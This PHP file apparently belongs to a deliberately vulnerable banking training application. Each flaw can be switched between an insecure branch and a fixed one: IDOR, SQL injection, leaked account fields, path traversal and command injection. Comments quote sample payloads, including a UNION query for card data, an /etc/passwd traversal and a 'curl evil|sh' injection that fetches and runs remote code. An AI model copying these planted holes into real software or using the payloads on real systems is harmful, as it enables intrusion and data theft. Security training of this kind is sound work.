<?php

declare(strict_types=1);

/**
 * Shared statement/account logic used by BOTH the HTML statements page and the
 * accounts JSON API, so vuln/secure behaviour lives in one place.
 *
 * Governing vulns:
 *   transfer.l1   IDOR on account_id (CWE-639) — account list/detail/statement
 *                 ownership not enforced.
 *   statements.g2 SQL injection (CWE-89)       — date-range filter concatenated.
 *   statements.g4 Reflected XSS (CWE-79)       — search term echoed unescaped
 *                 (handled at render time via vuln_out()).
 *   statements.g8 Path traversal (CWE-22)      — CSV export ?file= not sanitised.
 *   accounts.l19  Hidden API fields (CWE-213)  — internal columns leaked.
 */

if (!function_exists('stmt_list_accounts')) {

    /**
     * List accounts. IDOR (transfer.l1): at vuln levels EVERY account is
     * returned, not just the current user's. accounts.l19 adds internal fields.
     *
     * @return list<array<string,mixed>>
     */
    function stmt_list_accounts(PDO $pdo, TrainingEngine $engine, int $currentUserId): array
    {
        $idorVuln   = $engine->isVulnerable('transfer', 'l1');
        $hiddenVuln = $engine->isVulnerable('accounts', 'l19');

        // @vuln-start: hidden API fields — internal columns exposed (accounts.l19)
        // @fix-start: hidden API fields — public column allow-list only (accounts.l19)
        $cols = $hiddenVuln
            ? 'a.id, a.user_id, a.account_number, a.account_type, a.balance,
               a.daily_limit, a.is_active, a.created_at, u.role AS owner_role,
               u.email AS owner_email'
            : 'a.id, a.account_number, a.account_type, a.balance';
        // @vuln-end
        // @fix-end

        if ($idorVuln) {
            // @vuln-start: account-list IDOR — every account returned, no user scope (transfer.l1)
            $sql = "SELECT $cols FROM accounts a JOIN users u ON u.id = a.user_id ORDER BY a.id";
            return $pdo->query($sql)->fetchAll();
            // @vuln-end
        }

        $sql = "SELECT $cols FROM accounts a JOIN users u ON u.id = a.user_id
                 WHERE a.user_id = :uid ORDER BY a.id";
        $stmt = $pdo->prepare($sql);
        $stmt->execute([':uid' => $currentUserId]);
        return $stmt->fetchAll();
    }

    /**
     * Fetch one account by id. IDOR (transfer.l1): at vuln levels any id works;
     * at the secure level the account must belong to the current user.
     *
     * @return array<string,mixed>|null
     */
    function stmt_get_account(PDO $pdo, TrainingEngine $engine, int $currentUserId, int $accountId): ?array
    {
        $idorVuln   = $engine->isVulnerable('transfer', 'l1');
        $hiddenVuln = $engine->isVulnerable('accounts', 'l19');

        $cols = $hiddenVuln
            ? 'a.id, a.user_id, a.account_number, a.account_type, a.balance,
               a.daily_limit, a.is_active, a.created_at, u.role AS owner_role,
               u.email AS owner_email, u.pan AS owner_pan'
            : 'a.id, a.account_number, a.account_type, a.balance';

        if ($idorVuln) {
            $stmt = $pdo->prepare("SELECT $cols FROM accounts a JOIN users u ON u.id = a.user_id WHERE a.id = :id");
            $stmt->execute([':id' => $accountId]);
        } else {
            $stmt = $pdo->prepare("SELECT $cols FROM accounts a JOIN users u ON u.id = a.user_id WHERE a.id = :id AND a.user_id = :uid");
            $stmt->execute([':id' => $accountId, ':uid' => $currentUserId]);
        }
        $row = $stmt->fetch();
        return $row ?: null;
    }

    /**
     * Fetch transactions for an account with an optional date range + search.
     *
     * statements.g2 SQLi: at vuln levels from_date/to_date are concatenated
     * straight into the WHERE clause, enabling UNION-based extraction, e.g.
     *   to_date = 2099-01-01' UNION SELECT card_number_encrypted,cvv_encrypted,...
     *
     * @return array{rows:list<array<string,mixed>>,error:?string,sql:string}
     */
    function stmt_transactions(PDO $pdo, TrainingEngine $engine, int $accountId, string $from, string $to, string $q): array
    {
        if (!g2_is_secure()) {
            // @vuln-start: SQLi in statement filter — concatenated terms (statements.g2)
            // The graduated g2_term() applies L1 blacklist / L2 quote-escape;
            // level 0 leaves the term raw -> UNION injection.
            $f = g2_term($from);
            $t = g2_term($to);
            $qq = g2_term($q);
            $sql = "SELECT created_at, remarks, mode, status, amount, from_account_id, to_account_id
                      FROM transactions
                     WHERE (from_account_id = $accountId OR to_account_id = $accountId)";
            if ($from !== '') {
                $sql .= " AND created_at >= '$f'";
            }
            if ($to !== '') {
                $sql .= " AND created_at <= '$t'";
            }
            if ($q !== '') {
                $sql .= " AND remarks LIKE '%$qq%'";
            }
            $sql .= ' ORDER BY created_at DESC';
            try {
                $rows = $pdo->query($sql)->fetchAll();
                return ['rows' => $rows, 'error' => null, 'sql' => $sql];
            } catch (PDOException $e) {
                return ['rows' => [], 'error' => l18_error($e, 'Query failed.'), 'sql' => $sql];
            }
            // @vuln-end
        }

        // @fix-start: SQLi in statement filter — fully parameterized (statements.g2)
        $sql = 'SELECT created_at, remarks, mode, status, amount, from_account_id, to_account_id
                  FROM transactions
                 WHERE (from_account_id = :a1 OR to_account_id = :a2)';
        $bind = [':a1' => $accountId, ':a2' => $accountId];
        if ($from !== '') {
            $sql .= ' AND created_at >= :from';
            $bind[':from'] = $from;
        }
        if ($to !== '') {
            $sql .= ' AND created_at <= :to';
            $bind[':to'] = $to;
        }
        if ($q !== '') {
            $sql .= ' AND remarks LIKE :q';
            $bind[':q'] = '%' . $q . '%';
        }
        $sql .= ' ORDER BY created_at DESC';
        $stmt = $pdo->prepare($sql);
        $stmt->execute($bind);
        return ['rows' => $stmt->fetchAll(), 'error' => null, 'sql' => $sql];
        // @fix-end
    }

    /**
     * Resolve the file to stream for CSV export.
     *
     * statements.g8 Path traversal: at vuln levels a ?file= parameter is read
     * from disk with NO sanitisation, so ?file=../../../../etc/passwd escapes
     * the export directory. At the secure level we basename() it and confine to
     * the whitelisted export directory.
     *
     * @return array{mode:string,path:?string,name:string}
     *         mode = 'file' (stream this path) | 'generate' (build from txns)
     */
    function stmt_export_target(TrainingEngine $engine, string $file): array
    {
        $exportDir = __DIR__ . '/../../exports';

        if ($file === '') {
            return ['mode' => 'generate', 'path' => null, 'name' => 'statement.csv'];
        }

        if ($engine->isVulnerable('statements', 'g8')) {
            // @vuln-start: path traversal — raw ?file= concatenation (statements.g8)
            return ['mode' => 'file', 'path' => $exportDir . '/' . $file, 'name' => basename($file)];
            // @vuln-end
        }

        // @fix-start: path traversal — basename() + confine to export dir + .csv (statements.g8)
        $safe = basename($file);
        if (!preg_match('/\.csv$/i', $safe)) {
            $safe .= '.csv';
        }
        return ['mode' => 'file', 'path' => $exportDir . '/' . $safe, 'name' => $safe];
        // @fix-end
    }

    /**
     * Build a CSV string from transaction rows.
     *
     * @param list<array<string,mixed>> $rows
     */
    function stmt_rows_to_csv(array $rows): string
    {
        $out = "Date,Description,Mode,Status,Amount\n";
        foreach ($rows as $r) {
            $line = [
                substr((string) $r['created_at'], 0, 10),
                str_replace([',', "\n", "\r"], ' ', (string) ($r['remarks'] ?? '')),
                (string) $r['mode'],
                (string) $r['status'],
                number_format((float) $r['amount'], 2, '.', ''),
            ];
            $out .= implode(',', $line) . "\n";
        }
        return $out;
    }

    /**
     * Generate a PDF statement by shelling out to a converter.
     *
     * statements.g9 Command injection (CWE-78): at vuln levels the user-supplied
     * output filename is concatenated into an exec() command line with no
     * escaping, so shell metacharacters in the filename run as commands:
     *
     *     ?filename=stmt.pdf;id;          -> runs `id`
     *     ?filename=x.pdf;curl evil|sh;   -> arbitrary RCE
     *
     * (wkhtmltopdf may not be installed — irrelevant: the injected command runs
     * before/around it regardless. We capture combined output so the injected
     * command's result is visible, which is how a learner confirms the exploit.)
     *
     * Level 3: escapeshellarg() around every user value.
     *
     * @return array{ok:bool,cmd:string,output:string}
     */
    function stmt_export_pdf(TrainingEngine $engine, string $filename, string $html): array
    {
        $src = '/tmp/' . bin2hex(random_bytes(4)) . '.html';
        @file_put_contents($src, $html);

        if ($engine->isVulnerable('statements', 'g9')) {
            // @vuln-start: command injection — unescaped filename in exec() (statements.g9)
            $cmd = "wkhtmltopdf $src /tmp/$filename 2>&1";
            // @vuln-end
        } else {
            // @fix-start: command injection — escapeshellarg() on all inputs (statements.g9)
            $safe = '/tmp/' . preg_replace('/[^A-Za-z0-9._-]/', '', basename($filename));
            $cmd  = 'wkhtmltopdf ' . escapeshellarg($src) . ' ' . escapeshellarg($safe) . ' 2>&1';
            // @fix-end
        }

        $output = (string) shell_exec($cmd);
        @unlink($src);
        return ['ok' => true, 'cmd' => $cmd, 'output' => $output];
    }
}
